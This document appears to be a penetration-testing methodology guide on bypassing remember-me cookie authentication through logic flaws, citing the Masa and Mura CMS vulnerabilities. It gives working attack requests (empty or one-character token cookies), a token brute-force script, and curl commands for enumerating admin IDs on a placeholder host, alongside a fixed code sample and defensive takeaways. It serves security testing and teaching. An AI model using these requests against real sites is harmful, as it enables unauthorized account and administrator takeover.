# Remember-Me Cookie Authentication Bypass via Logic Flaw

## Overview

Persistent login logic flaws enable auth bypass w/o password. Patterns:
1. **Empty-value short-circuit** — `if not token or token == hash` → empty token short-circuits
2. **Wrong field for lookup** — user looked up by attacker-controlled `userid` cookie; token match not enforced
3. **Predictable token** — derived from timestamp/email/sequential ID → brute-forceable
4. **No integrity check before decryption** — empty ciphertext returns empty string → triggers empty-value bypass

Dangerous: handler runs on every request → any URL valid attack vector.

## Indicators of Vulnerability

- App sets both `userid` (or `user_id`, `uid`) cookie and separate `token`/`hash`/`rememberme` cookie on login
- Remember-me token appears fixed-length hex/base64 not changing between sessions
- Server responds differently to valid `userid` + empty `token` vs. absent `token` cookie
- Unauthenticated API endpoint leaks user identifiers (UUIDs, numeric IDs, usernames)
- Server-side framework uses encryption returning empty strings on empty/minimal input (CFML, older PHP, custom XOR)
- Global request handler (`onRequestStart`, middleware, filter) processes remember-me on every request

## Exploitation Methodology

### Pattern 1: Empty Token Short-Circuit

1. Obtain valid user identifier — via unauthenticated API, directory listing, error disclosure, or IDOR.
2. Craft bypass:
   ```
   Cookie: userid=<target-user-id>; rememberme=
   ```
3. Send to any URL — if handler runs globally, all URLs valid. Observe authenticated response.
4. Target administrator user ID for privileged access.

### Pattern 2: Predictable Token Brute Force

```python
import hashlib, time

# Example: token = md5(email + str(unix_timestamp_at_registration))
for ts in range(int(time.time()) - 86400, int(time.time())):
    candidate = hashlib.md5(f"victim@target.example.com{ts}".encode()).hexdigest()
    # Test candidate
```

### Pattern 3: Missing Token Validation Before Decryption

Test both:
- Empty `token` cookie value
- Single-character values (`A`, `0`, `=`) causing decryption to return empty string

## Example Requests and Responses

```http
GET /api/v1/users?method=findQuery HTTP/1.1
Host: target.example.com
# Response may return UUIDs/numeric IDs unauthenticated — target admin ID
```

```http
# Empty token bypass
GET /dashboard HTTP/1.1
Host: target.example.com
Cookie: userid=<target-user-uuid>; rememberme=
```

```http
# Single character token
GET /dashboard HTTP/1.1
Host: target.example.com
Cookie: userid=<target-user-uuid>; rememberme=A
```

```python
# Vulnerable — empty token short-circuits hash comparison
def remember_me(userid, token):
    user = db.get_user(userid)
    # BUG: if token is empty, not token evaluates True → comparison never runs
    if not token or token == user.remember_hash:
        login(user)

# Fixed — both fields must be non-empty AND match
def remember_me(userid, token):
    user = db.get_user(userid)
    if userid and token and token == user.remember_hash:
        login(user)
```

```bash
# Check for separate userid and token/hash cookies after login
curl -c cookies.txt -b cookies.txt -X POST https://target.example.com/login \
  -d 'username=test@example.com&password=test&rememberme=1'
cat cookies.txt

# Test empty token bypass
curl -v -b 'userid=<uuid>; rememberme=' https://target.example.com/dashboard
# Compare with: -b 'userid=<uuid>; rememberme=invalidtoken'
# Differing responses indicate empty value handled differently

# Enumerate admin user IDs
curl https://target.example.com/api/v1/users | jq '.[].id'
```

## Validation

- Confirm access to authenticated content (dashboard, profile, admin panel) without valid password.
- Verify session operates under targeted user's identity.
- Demonstrate privilege escalation by targeting administrator user ID from enumeration.
- Show bypass works on multiple URLs if vulnerable handler runs globally.

## Key Takeaways

- Remember-me logic flaws are server-side — removing checkbox from UI doesn't fix server-side bypass.
- Always validate token is both non-empty AND matches stored value — OR condition short-circuiting on empty = root cause.
- Encrypted tokens need HMAC verified before decryption; relying on decrypted length is insufficient.
- User identifiers in remember-me cookies often obtainable from unauthenticated APIs — token is only secret.
- Global handlers processing remember-me on every request expand attack surface to every URL.
- Tokens: cryptographically random, stored as hash server-side, rotated on each use (ratchet model).

## Real-World Example

CVE-2022-47002 (Masa CMS) and CVE-2022-47003 (Mura CMS): `rememberMe()` used `if (!len(userHash) || userHash == storedHash)` — empty or trivially-encrypted `userHash` bypassed auth for any user with known UUID. UUIDs obtainable from unauthenticated JSON API → unauthenticated takeover of any account including admins.
